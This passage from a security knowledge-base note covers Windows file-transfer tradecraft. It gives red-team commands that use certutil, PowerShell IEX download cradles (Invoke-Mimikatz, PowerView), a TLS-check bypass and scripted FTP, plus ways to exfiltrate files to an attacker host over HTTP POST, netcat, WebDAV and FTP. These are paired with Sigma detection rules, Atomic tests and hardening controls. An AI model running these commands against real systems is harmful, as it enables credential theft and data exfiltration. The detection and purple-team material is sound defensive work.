> :: Purge certutil cache metadata to minimize forensic artifacts
> certutil.exe -urlcache -split -f http://10.10.14.X:8000/nc.exe delete
> ```

---

## ⚡ PowerShell Cradle Engineering: .NET WebClient & In-Memory Ingestion

Most enterprise perimeter firewalls permit outbound `HTTP` (TCP 80) and `HTTPS` (TCP 443). PowerShell provides multiple programmatic primitives for in-memory and disk staging.

### .NET `System.Net.WebClient` Architecture Overview

| Method | Execution Model | Return Type | Operational Usage |
| :--- | :--- | :--- | :--- |
| `OpenRead` | Synchronous | `System.IO.Stream` | Reads remote payload stream for immediate processing |
| `OpenReadAsync` | Non-blocking Thread | `System.IO.Stream` | Asynchronous stream reading |
| `DownloadData` | Synchronous | `Byte[]` Array | Ingests binary shellcode directly into byte array for memory injection |
| `DownloadDataAsync` | Non-blocking Thread | `Byte[]` Array | Asynchronous shellcode download |
| `DownloadFile` | Synchronous | Local Disk File | Writes remote payload directly to destination file path |
| `DownloadFileAsync` | Non-blocking Thread | Local Disk File | Background download without freezing execution context |
| `DownloadString` | Synchronous | `System.String` | Ingests scripts directly into memory for execution via `IEX` |
| `DownloadStringAsync`| Non-blocking Thread | `System.String` | Asynchronous string ingestion |

---

### Disk Staging with `DownloadFile`

> [!red-team] WEBCLIENT_CRADLE // SYSTEM.NET.WEBCLIENT DISK STAGING
> ```powershell
> # Synchronous file download
> (New-Object Net.WebClient).DownloadFile(
>     'https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/dev/Recon/PowerView.ps1',
>     'C:\Users\Public\Downloads\PowerView.ps1'
> )
> 
> # Asynchronous non-blocking background download
> (New-Object Net.WebClient).DownloadFileAsync(
>     'https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1',
>     'C:\Users\Public\Downloads\PowerViewAsync.ps1'
> )
> ```

---

### Fileless In-Memory Ingestion via `DownloadString` & `IEX`

Bypasses disk-based antivirus scans by streaming code directly into the PowerShell runtime:

> [!red-team] MEMORY_INJECTION // FILELESS IN-MEMORY INGESTION (IEX CRADLE)
> ```powershell
> # Standard WebClient IEX Execution
> IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/EmpireProject/Empire/master/data/module_source/credentials/Invoke-Mimikatz.ps1')
> 
> # Pipeline Execution Architecture
> (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/EmpireProject/Empire/master/data/module_source/credentials/Invoke-Mimikatz.ps1') | IEX
> ```

---

### Modern PowerShell 3.0+ `Invoke-WebRequest`

> [!red-team] NATIVE_CRADLE // POWERSHELL 3.0+ INVOKE-WEBREQUEST STAGER
> ```powershell
> # Standard Invoke-WebRequest (aliases: iwr, curl, wget)
> Invoke-WebRequest -Uri 'https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/dev/Recon/PowerView.ps1' -OutFile 'PowerView.ps1'
> ```

---

### Egress Exception Handling & Defensive Bypass Cradles

#### 1. Internet Explorer Engine First-Launch Bypass (`-UseBasicParsing`)
On newly deployed Windows instances or non-interactive shells, `Invoke-WebRequest` may fail if the Internet Explorer first-launch wizard has not run:

```text
Invoke-WebRequest : The response content cannot be parsed because the Internet Explorer engine is not available, or Internet Explorer's first-launch configuration is not complete.
```

**Bypass:**
> [!red-team] IE_ENGINE_BYPASS // INVOKE-WEBREQUEST -USEBASICPARSING BYPASS
> ```powershell
> # Force basic parsing engine (no IE dependency)
> Invoke-WebRequest -Uri 'http://10.10.14.X:8000/PowerView.ps1' -UseBasicParsing | IEX
> ```

#### 2. SSL/TLS Certificate Validation Override (Untrusted Certificates)
When staging payloads over HTTPS using self-signed penetration testing certificates, PowerShell will reject the connection:

```text
Exception calling "DownloadString" with "1" argument(s): "The underlying connection was closed: Could not establish trust relationship for the SSL/TLS secure channel."
```

**Bypass:**
> [!red-team] TLS_OVERRIDE // SSL CERTIFICATE VALIDATION CALLBACK BYPASS
> ```powershell
> # Disable certificate trust verification across the current session thread
> [System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}
> 
> # Now execute untrusted HTTPS download cradle
> IEX (New-Object Net.WebClient).DownloadString('https://10.10.14.X:8443/PSUpload.ps1')
> ```

---

## ⚡ FTP Ingress Staging & Non-Interactive Batch Scripting

When outbound HTTP/SMB ports are heavily inspected or restricted, TCP Port 21 (FTP) provides a dependable living-off-the-land transport channel.

### 1. Attacker Infrastructure: Python3 PyFtpdLib Deployment
Deploy an ephemeral, anonymous FTP staging listener on the attack host:

> [!red-team] FTP_INFRASTRUCTURE // PYTHON PYFTPDLIB EPHEMERAL LISTENER
> ```bash
> # Install lightweight asynchronous FTP library
> sudo pip3 install pyftpdlib
> 
> # Launch FTP listener bound to standard TCP port 21
> sudo python3 -m pyftpdlib --port 21
> ```

### 2. Target Ingestion via PowerShell `Net.WebClient`
Download payloads without spawning external shell processes:

> [!red-team] POWERSHELL_FTP // WEBCLIENT ASYNCHRONOUS FTP INGESTION
> ```powershell
> (New-Object Net.WebClient).DownloadFile('ftp://10.10.14.X/nc.exe', 'C:\Users\Public\nc.exe')
> ```

### 3. Non-Interactive FTP Batch Scripting
Standard Windows `ftp.exe` requires an interactive TTY. In restricted reverse shells or blind command execution contexts, automate the transfer using a sequential redirection script:

> [!red-team] SCRIPTED_FTP // NON-INTERACTIVE BATCH REDIRECTION PIPELINE
> ```cmd
> :: Generate batch instruction file
> echo open 10.10.14.X > ftpcommand.txt
> echo USER anonymous >> ftpcommand.txt
> echo binary >> ftpcommand.txt
> echo GET nc.exe >> ftpcommand.txt
> echo bye >> ftpcommand.txt
> 
> :: Execute batch script non-interactively (-v: suppress display, -n: suppress auto-login, -s: script file)
> ftp -v -n -s:ftpcommand.txt
> 
> :: Securely purge command file
> del ftpcommand.txt
> ```

---

## 📤 Adversary Exfiltration & Tactical Upload Operations

Exfiltrating harvested credentials, Active Directory ntds.dit databases, source code, and triage dumps from compromised endpoints requires specialized upload vectors capable of bypassing egress filters.

<!-- HOLOGRAPHIC EXFILTRATION RADAR COMPONENT -->
<div class="holo-glass-container holo-red-accent holo-grid-bg" style="margin: 18px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(255, 0, 85, 0.3); padding-bottom: 8px; margin-bottom: 12px;">
    <span style="color: #ff0055; font-weight: bold; font-size: 12px;">📤 ADVERSARY EXFILTRATION TELEMETRY &amp; UPLOAD CHANNELS</span>
    <span class="holo-badge holo-badge-red">DATA STAGING: IN-MEMORY &amp; ENCRYPTED</span>
  </div>
  <div style="display: grid; grid-template-columns: repeat(4, 1fr); gap: 10px; font-size: 10px; text-align: center;">
    <div class="holo-subpanel" style="border-top: 2px solid #00f0ff;">
      <div style="color: #00f0ff; font-weight: bold;">BASE64 TTY</div>
      <div style="color: #a5c5dc; margin-top: 2px;">Zero Network Socket</div>
    </div>
    <div class="holo-subpanel" style="border-top: 2px solid #00ff66;">
      <div style="color: #00ff66; font-weight: bold;">HTTP/S POST</div>
      <div style="color: #a5c5dc; margin-top: 2px;">uploadserver / Netcat</div>
    </div>
    <div class="holo-subpanel" style="border-top: 2px solid #ffd700;">
      <div style="color: #ffd700; font-weight: bold;">WEBDAV HTTP</div>
      <div style="color: #a5c5dc; margin-top: 2px;">DavWWWRoot Transit</div>
    </div>
    <div class="holo-subpanel" style="border-top: 2px solid #b026ff;">
      <div style="color: #b026ff; font-weight: bold;">FTP PUT</div>
      <div style="color: #a5c5dc; margin-top: 2px;">Scripted Batch Ingest</div>
    </div>
  </div>
</div>

### 1. Dual-Direction Base64 Serialization & Hash Auditing
When all outbound sockets are dropped, serialize target files to Base64 in terminal output, copy the stream, and rebuild on the attacker machine:

> [!red-team] TARGET_ENCODE // POWERSHELL FILE SERIALIZATION & MD5 AUDIT
> ```powershell
> # 1. Encode target artifact to Base64 in terminal buffer
> [Convert]::ToBase64String((Get-Content -Path "C:\Windows\system32\drivers\etc\hosts" -Encoding Byte))
> 
> # 2. Calculate source cryptographic hash
> Get-FileHash "C:\Windows\system32\drivers\etc\hosts" -Algorithm MD5 | Select-Object -ExpandProperty Hash
> # Output: 3688374325B992DEF12793500307566D
> ```

> [!red-team] ATTACKER_DECODE // LINUX RECONSTRUCTION & INTEGRITY CONFIRMATION
> ```bash
> # 1. Paste Base64 string and decode into destination file
> echo "IyBDb3B5cmlnaHQgKGMp..." | base64 -d > hosts
> 
> # 2. Confirm byte integrity with md5sum
> md5sum hosts
> # Output: 3688374325b992def12793500307566d  hosts
> ```

---

### 2. PowerShell Multipart Web Uploads (`uploadserver` & `PSUpload.ps1`)
Standard webservers do not accept HTTP POST uploads by default. The extended Python `uploadserver` module enables seamless multipart form uploads from PowerShell.

> [!red-team] ATTACKER_UPLOAD_SERVER // PYTHON HTTP UPLOADSERVER LISTENER
> ```bash
> # Install and start upload server on attack machine
> pip3 install uploadserver
> python3 -m uploadserver 8000
> # Serving HTTP on 0.0.0.0 port 8000 (File upload available at /upload)
> ```

> [!red-team] TARGET_PSUPLOAD // POWERSHELL RESTMETHOD MULTIPART UPLOAD
> ```powershell
> # 1. Stage in-memory upload helper script (PSUpload.ps1)
> IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/juliourena/plaintext/master/Powershell/PSUpload.ps1')
> 
> # 2. Transmit target artifact to remote upload server
> Invoke-FileUpload -Uri http://10.10.14.X:8000/upload -File C:\Windows\System32\drivers\etc\hosts
> # Output: [+] File Uploaded: C:\Windows\System32\drivers\etc\hosts
> ```

---

### 3. Raw Socket Netcat Base64 POST Streaming
Exfiltrate sensitive data over HTTP using standard `Invoke-WebRequest` POST requests directed at a raw Netcat listener:

> [!red-team] ATTACKER_NETCAT // RAW PORT LISTENER & STREAM CAPTURE
> ```bash
> # Listen on port 8000 to catch incoming HTTP POST payload
> nc -lvnp 8000 > exfil_capture.txt
> ```

> [!red-team] TARGET_HTTP_POST // POWERSHELL BASE64 POST EXFILTRATION
> ```powershell
> # Encode file and transmit in HTTP POST body
> $b64 = [System.Convert]::ToBase64String((Get-Content -Path 'C:\Windows\System32\drivers\etc\hosts' -Encoding Byte))
> Invoke-WebRequest -Uri http://10.10.14.X:8000/ -Method POST -Body $b64 -UseBasicParsing
> ```

> [!red-team] ATTACKER_CARVE // EXTRACT & DECODE RECONSTRUCTED ARTIFACT
> ```bash
> # Extract Base64 string from captured HTTP request headers and decode
> grep -v "HTTP/" exfil_capture.txt | tail -n 1 | base64 -d > exfil_hosts
> ```

---

### 4. WebDAV HTTP File Upload & Remote Staging
When SMB egress (TCP 445) is prohibited, exfiltrate files directly to an attacker WebDAV server over standard HTTP:

> [!red-team] WEBDAV_EXFIL // DIRECT COPY TO WEBDAV DAVWWWROOT
> ```cmd
> :: Upload sensitive archives to WebDAV root
> copy C:\Users\john\Desktop\SourceCode.zip \\10.10.14.X\DavWWWRoot\
> 
> :: Alternative: Direct copy to custom WebDAV share directory
> copy C:\Users\john\Desktop\SourceCode.zip \\10.10.14.X\sharefolder\
> ```

---

### 5. Scripted Non-Interactive FTP File Exfiltration
Exfiltrate files to an attacker-controlled write-enabled FTP server:

> [!red-team] ATTACKER_FTP_WRITE // PYTHON WRITE-ENABLED FTP SERVER
> ```bash
> # Start FTP server with write permissions (--write flag)
> sudo python3 -m pyftpdlib --port 21 --write
> ```

> [!red-team] TARGET_FTP_EXFIL // POWERSHELL & BATCH PUT OPERATIONS
> ```powershell
> # Method A: PowerShell WebClient UploadFile
> (New-Object Net.WebClient).UploadFile('ftp://10.10.14.X/ftp-hosts', 'C:\Windows\System32\drivers\etc\hosts')
> ```
> 
> ```cmd
> :: Method B: Non-interactive batch PUT script
> echo open 10.10.14.X > ftp_up.txt
> echo USER anonymous >> ftp_up.txt
> echo binary >> ftp_up.txt
> echo PUT C:\Windows\System32\drivers\etc\hosts >> ftp_up.txt
> echo bye >> ftp_up.txt
> ftp -v -n -s:ftp_up.txt
> del ftp_up.txt
> ```

</div>

---

# 🔵 SECTION 02: BLUE TEAM DETECTION & PURPLE TEAM VALIDATION MATRIX

<div class="blue-team-section">

<div class="hud-grid" style="margin: 20px 0;">
  <div class="hud-card" style="border-left: 3px solid #00f0ff;">
    <div class="hud-label">EVENT ID 4688 / SYSMON 1</div>
    <div class="hud-value" style="color: #00f0ff; font-size: 12px;">COMMAND-LINE TELEMETRY</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Flags `certutil -urlcache`, `bitsadmin`, `powershell IEX`</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #ff0055;">
    <div class="hud-label">SYSMON EVENT ID 3</div>
    <div class="hud-value" style="color: #ff0055; font-size: 12px;">NETWORK CONNECTION</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Unusual processes connecting to outbound TCP 445 / 8000</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #00ff66;">
    <div class="hud-label">EVENT ID 4104</div>
    <div class="hud-value" style="color: #00ff66; font-size: 12px;">SCRIPT BLOCK LOGGING</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Captures de-obfuscated `DownloadString` & `WriteAllBytes`</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #b026ff;">
    <div class="hud-label">PURPLE VALIDATION</div>
    <div class="hud-value" style="color: #b026ff; font-size: 12px;">ATOMIC TEST T1105</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Simulated certutil & webclient ingestion verification</div>
  </div>
</div>

---

## 🔍 Forensic Artifacts & Detection Telemetry

### 1. Process Command-Line Observables (Event ID 4688 & Sysmon Event ID 1)
Suspicious command line invocations that require immediate SOC alert triage:

> [!blue-team] AUDIT_TELEMETRY // PROCESS COMMAND-LINE OBSERVABLES (EID 4688 / SYSMON 1)
> ```text
> Process: certutil.exe
> CommandLine: certutil.exe -urlcache -split -f http://*
> ParentProcess: cmd.exe / powershell.exe / wscript.exe
> 
> Process: bitsadmin.exe
> CommandLine: bitsadmin /transfer * http://* C:\*
> ```

### 2. Deep Script Block Forensics (PowerShell Event ID 4104)
Even when adversaries obfuscate cradle strings or utilize Base64, PowerShell Script Block Logging captures code **post-evaluation**:

> [!blue-team] KERNEL_FORENSICS // POWERSHELL SCRIPT BLOCK LOGGING (EID 4104)
> ```json
> {
>   "EventID": 4104,
>   "Channel": "Microsoft-Windows-PowerShell/Operational",
>   "Message": "Creating Scriptblock text (1 of 1):\n[IO.File]::WriteAllBytes(\"C:\\Users\\Public\\id_rsa\", [Convert]::FromBase64String(\"LS0tLS1...\"))",
>   "Keywords": ["Execute a Remote Command", "ScriptBlockLogging"]
> }
> ```

---

## 🛡️ Production Sigma Rules for Threat Hunting

### Sigma Rule 01: Remote File Ingestion via Certutil

> [!blue-team] SIGMA_DETECTION // RULE 01: INGRESS TOOL TRANSFER VIA CERTUTIL URLCACHE
> ```yaml
> title: Ingress Tool Transfer Via Certutil URLCache
> id: e4b6ae28-8b9a-4c22-b432-35d886915b01
> status: production
> description: Detects living-off-the-land file downloads using certutil.exe with the -urlcache argument.
> references:
>     - https://attack.mitre.org/techniques/T1105/
> tags:
>     - attack.t1105
>     - attack.command_and_control
> logsource:
>     category: process_creation
>     product: windows
> detection:
>     selection:
>         Image|endswith: '\certutil.exe'
>         CommandLine|contains:
>             - '-urlcache'
>             - '-split'
>     condition: selection
> falsepositives:
>     - Rare administrative maintenance scripts updating root certificates
> level: high
> ```

---

### Sigma Rule 02: Suspicious PowerShell Download Cradle

> [!blue-team] SIGMA_DETECTION // RULE 02: SUSPICIOUS POWERSHELL DOWNLOAD CRADLE
> ```yaml
> title: Suspicious PowerShell Download Cradle Invocation
> id: 9a3e201b-7221-4f18-bc19-5489021e9882
> status: production
> description: Detects PowerShell executing in-memory download cradles via System.Net.WebClient or Invoke-WebRequest.
> references:
>     - https://attack.mitre.org/techniques/T1059.001/
>     - https://attack.mitre.org/techniques/T1105/
> tags:
>     - attack.execution
>     - attack.t1059.001
>     - attack.t1105
> logsource:
>     category: process_creation
>     product: windows
> detection:
>     selection:
>         Image|endswith:
>             - '\powershell.exe'
>             - '\pwsh.exe'
>         CommandLine|contains:
>             - 'DownloadString'
>             - 'DownloadFile'
>             - 'DownloadData'
>             - 'Net.WebClient'
>             - 'UseBasicParsing'
>             - 'ServerCertificateValidationCallback'
>     condition: selection
> falsepositives:
>     - IT deployment automation scripts (filter by parent executable and service account)
> level: high
> ```

---

### Sigma Rule 03: WebDAV Ingress & DavWWWRoot Mini-Redirector Activity

> [!blue-team] SIGMA_DETECTION // RULE 03: WEBDAV UNC MINI-REDIRECTOR ACCESS
> ```yaml
> title: Suspicious WebDAV Mini-Redirector UNC Path Access
> id: 3f71c429-1a05-4f48-a89e-26f5d8172901
> status: production
> description: Detects command execution, script engines, or utilities accessing remote shares via WebDAV DavWWWRoot keyword.
> references:
>     - https://attack.mitre.org/techniques/T1105/
>     - https://attack.mitre.org/techniques/T1048.003/
> tags:
>     - attack.t1105
>     - attack.t1048.003
>     - attack.command_and_control
> logsource:
>     category: process_creation
>     product: windows
> detection:
>     selection:
>         CommandLine|contains:
>             - '\DavWWWRoot\'
>             - '\\DavWWWRoot'
>     condition: selection
> falsepositives:
>     - Legitimate administrative interactions with SharePoint WebDAV document libraries
> level: high
> ```

---

### Sigma Rule 04: Script-Driven Non-Interactive FTP Ingestion & Exfiltration

> [!blue-team] SIGMA_DETECTION // RULE 04: SCRIPT-DRIVEN NON-INTERACTIVE FTP TRANSFER
> ```yaml
> title: Non-Interactive FTP Script Execution
> id: b8942df1-7e3c-4911-9a72-8824df9021a3
> status: production
> description: Detects windows ftp.exe executing commands non-interactively via the -s script flag.
> references:
>     - https://attack.mitre.org/techniques/T1105/
>     - https://attack.mitre.org/techniques/T1048.003/
> tags:
>     - attack.t1105
>     - attack.t1048.003
>     - attack.exfiltration
> logsource:
>     category: process_creation
>     product: windows
> detection:
>     selection:
>         Image|endswith: '\ftp.exe'
>         CommandLine|contains:
>             - '-s:'
>             - '/s:'
>     condition: selection
> falsepositives:
>     - Legacy enterprise automated backup scripts (tune by parent image and staging directories)
> level: medium
> ```

---

### Sigma Rule 05: Suspicious PowerShell HTTP POST Data Exfiltration

> [!blue-team] SIGMA_DETECTION // RULE 05: SUSPICIOUS POWERSHELL REST / POST EXFILTRATION
> ```yaml
> title: PowerShell Multipart HTTP Upload / Base64 POST
> id: 7e2b10ca-51d8-4f81-9b16-43f11c75c899
> status: production
> description: Detects PowerShell initiating outbound HTTP POST requests with raw Base64 data bodies or file stream uploads.
> references:
>     - https://attack.mitre.org/techniques/T1048.003/
>     - https://attack.mitre.org/techniques/T1059.001/
> tags:
>     - attack.exfiltration
>     - attack.t1048.003
>     - attack.t1059.001
> logsource:
>     category: process_creation
>     product: windows
> detection:
>     selection:
>         Image|endswith:
>             - '\powershell.exe'
>             - '\pwsh.exe'
>         CommandLine|contains:
>             - 'Invoke-RestMethod'
>             - 'Invoke-WebRequest'
>             - 'iwr '
>             - 'irm '
>         CommandLine|contains|all:
>             - '-Method POST'
>     selection_body:
>         CommandLine|contains:
>             - '-Body $b64'
>             - '-Body [Convert]::'
>             - 'Invoke-FileUpload'
>     condition: selection and selection_body
> falsepositives:
>     - DevOps pipeline deployment telemetry scripts
> level: high
> ```

---

## 💜 Purple Team Adversary Emulation & Verification Runbook

Validate your organization's detection posture by executing controlled Atomic Red Team tests against monitored test endpoints:

<!-- HOLOGRAPHIC PURPLE TEAM EMULATION MATRIX -->
<div class="holo-glass-container holo-purple-accent holo-grid-bg" style="margin: 20px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(176, 38, 255, 0.4); padding-bottom: 8px; margin-bottom: 14px;">
    <span style="color: #b026ff; font-weight: bold; font-size: 13px; letter-spacing: 0.8px;">💜 PURPLE TEAM ATOMIC ADVERSARY EMULATION MATRIX</span>
    <span class="holo-badge holo-badge-purple">8-POINT COMPLIANCE VERIFICATION</span>
  </div>
  
  <div style="overflow-x: auto;">
    <table style="width: 100%; border-collapse: collapse; font-size: 11px; font-family: var(--font-monospace, monospace);">
      <thead>
        <tr style="border-bottom: 2px solid rgba(176, 38, 255, 0.4); color: #e0f7f6; background: rgba(176, 38, 255, 0.08);">
          <th style="padding: 10px; text-align: left;">TEST ID</th>
          <th style="padding: 10px; text-align: left;">MITRE TECHNIQUE</th>
          <th style="padding: 10px; text-align: left;">ATOMIC TEST COMMAND</th>
          <th style="padding: 10px; text-align: left;">EXPECTED DETECTION</th>
          <th style="padding: 10px; text-align: center;">AUDIT LOG</th>
        </tr>
      </thead>
      <tbody>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-T1105-01</td>
          <td style="padding: 10px; color: #00f0ff;">Certutil Cache Ingress</td>
          <td style="padding: 10px;"><code>certutil.exe -urlcache -split -f http://127.0.0.1/test.txt C:\Temp\t.txt</code></td>
          <td style="padding: 10px; color: #00ff66;">Sigma <code>certutil_urlcache</code> Alert</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-cyan">Sysmon 1 / 11</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06); background: rgba(255, 255, 255, 0.02);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-T1105-02</td>
          <td style="padding: 10px; color: #00f0ff;">PowerShell Memory Cradle</td>
          <td style="padding: 10px;"><code>powershell.exe -c "IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1/a')"</code></td>
          <td style="padding: 10px; color: #00ff66;">SOC In-Memory WebClient Cradle Alert</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-purple">EID 4104</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-T1105-03</td>
          <td style="padding: 10px; color: #00f0ff;">WebDAV DavWWWRoot Ingress</td>
          <td style="padding: 10px;"><code>cmd.exe /c copy \\127.0.0.1\DavWWWRoot\payload.exe C:\Temp\p.exe</code></td>
          <td style="padding: 10px; color: #00ff66;">Sigma <code>webdav_davwwwroot</code> Alert</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-cyan">Sysmon 1 / 3</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06); background: rgba(255, 255, 255, 0.02);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-T1105-04</td>
          <td style="padding: 10px; color: #00f0ff;">Scripted Non-Interactive FTP</td>
          <td style="padding: 10px;"><code>ftp.exe -v -n -s:ftpcommand.txt</code></td>
          <td style="padding: 10px; color: #00ff66;">Sigma <code>ftp_script_execution</code> Alert</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-amber">Sysmon 1</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-T1048-01</td>
          <td style="padding: 10px; color: #00f0ff;">Direct SMB Exfiltration</td>
          <td style="padding: 10px;"><code>cmd.exe /c copy C:\Users\Public\secret.txt \\127.0.0.1\share\</code></td>
          <td style="padding: 10px; color: #00ff66;">Outbound TCP 445 Network Anomaly</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-cyan">Sysmon 3</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06); background: rgba(255, 255, 255, 0.02);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-T1048-02</td>
          <td style="padding: 10px; color: #00f0ff;">WebDAV HTTP Exfiltration</td>
          <td style="padding: 10px;"><code>cmd.exe /c copy C:\Windows\Temp\dump.zip \\127.0.0.1\DavWWWRoot\</code></td>
          <td style="padding: 10px; color: #00ff66;">HTTP PROPFIND / PUT via WebClient Service</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-cyan">Sysmon 1 / 3</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-T1048-03</td>
          <td style="padding: 10px; color: #00f0ff;">Scripted FTP PUT Exfiltration</td>
          <td style="padding: 10px;"><code>ftp.exe -v -n -s:ftp_up.txt</code></td>
          <td style="padding: 10px; color: #00ff66;">Non-Standard Outbound TCP Port 21 Traffic</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-amber">Sysmon 3</span></td>
        </tr>
        <tr>
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-T1048-04</td>
          <td style="padding: 10px; color: #00f0ff;">PowerShell Multipart REST Exfil</td>
          <td style="padding: 10px;"><code>Invoke-WebRequest -Uri http://127.0.0.1:8000/ -Method POST -Body $b64</code></td>
          <td style="padding: 10px; color: #00ff66;">Sigma <code>powershell_post_exfiltration</code> Alert</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-purple">EID 4104</span></td>
        </tr>
      </tbody>
    </table>
  </div>
</div>

---

## 🔒 Enterprise Hardening & Defense-in-Depth Control Plane

<!-- HOLOGRAPHIC BLUE TEAM HARDENING GRID -->
<div class="holo-glass-container holo-blue-accent holo-grid-bg" style="margin: 20px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 229, 255, 0.35); padding-bottom: 8px; margin-bottom: 14px;">
    <span style="color: #00e5ff; font-weight: bold; font-size: 13px; letter-spacing: 0.8px;">🛡️ DEFENSIVE ARCHITECTURE &amp; ATTACK SURFACE REDUCTION CONTROLS</span>
    <span class="holo-badge holo-badge-cyan">ZERO-TRUST POLICY</span>
  </div>
  
  <div style="display: grid; grid-template-columns: repeat(auto-fit, minmax(240px, 1fr)); gap: 12px;">
    <div class="holo-subpanel" style="border-left: 3px solid #00f0ff;">
      <div style="color: #00f0ff; font-weight: bold; font-size: 11px;">1. PERIMETER EGRESS FIREWALL</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Strictly block outbound <strong>TCP 445 (SMB)</strong>, <strong>TCP 139 (NetBIOS)</strong>, and <strong>TCP 21 (FTP)</strong> at perimeter firewalls. Force all HTTP/S egress through authenticated, TLS-decrypting forward proxies.
      </div>
    </div>
    
    <div class="holo-subpanel" style="border-left: 3px solid #ff0055;">
      <div style="color: #ff0055; font-weight: bold; font-size: 11px;">2. WEBDAV SERVICE HARDENING</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Disable the Windows WebClient service via Group Policy (GPO) to neutralize <code>DavWWWRoot</code> egress fallbacks:
        <code style="display: block; margin-top: 4px; color: #ffd700;">sc config WebClient start= disabled</code>
      </div>
    </div>
    
    <div class="holo-subpanel" style="border-left: 3px solid #00ff66;">
      <div style="color: #00ff66; font-weight: bold; font-size: 11px;">3. SMB GUEST ACCESS LOCKDOWN</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Enforce SMB guest logon blocks across all domain endpoints via PowerShell / Registry:
        <code style="display: block; margin-top: 4px; color: #00ff66;">Set-SmbClientConfiguration -EnableInsecureGuestLogons $false -Force</code>
      </div>
    </div>
    
    <div class="holo-subpanel" style="border-left: 3px solid #b026ff;">
      <div style="color: #b026ff; font-weight: bold; font-size: 11px;">4. POWERSHELL CLM &amp; WDAC</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Deploy Windows Defender Application Control (WDAC) enforcing <strong>Constrained Language Mode (CLM)</strong> for non-admin accounts, disabling .NET reflection and <code>[IO.File]::WriteAllBytes</code>.
      </div>
    </div>
    
    <div class="holo-subpanel" style="border-left: 3px solid #ffd700;">
      <div style="color: #ffd700; font-weight: bold; font-size: 11px;">5. ATTACK SURFACE REDUCTION (ASR)</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Enable Microsoft Defender ASR rules:
        <ul style="margin: 4px 0 0 14px; padding: 0;">
          <li>Block executable content from email client and webmail</li>
          <li>Block process creations originating from PSExec/WMI</li>
          <li>Block untrusted and unsigned processes that run from USB</li>
        </ul>
      </div>
    </div>
    
    <div class="holo-subpanel" style="border-left: 3px solid #00e5ff;">
      <div style="color: #00e5ff; font-weight: bold; font-size: 11px;">6. PROXY USER-AGENT HEURISTICS</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Generate SIEM/SOC alerts on anomalous non-browser HTTP User-Agents:
        <code style="display: block; margin-top: 4px; color: #00e5ff;">WindowsPowerShell/*, CertUtil URL Agent, curl/*, Wget/*</code>
      </div>
    </div>
  </div>
</div>

</div>

---

## 🔗 Knowledge Graph Neural Connections

* **Parent Operational Domain:** [[01 - Offensive Security]]
* **Upstream Infiltration Shells:** [[Types Of Shells]] | [[Initial FootHold]]
* **Downstream Privilege Escalation:** [[Privilege Escalation]]
* **Target Enumeration Primitives:** [[Enumeration]] | [[Web FootPrinting]]
* **Central Attack Nexus:** [[Attack Surface Telemetry & Threat Defense Nexus]]
* **Design System Reference:** [[Tactical UI Component Library]]
* **Incident Artifact Triage:** [[Incident Response]]
* **Hardening & Pipeline Security:** [[02 - DevSecOps]]
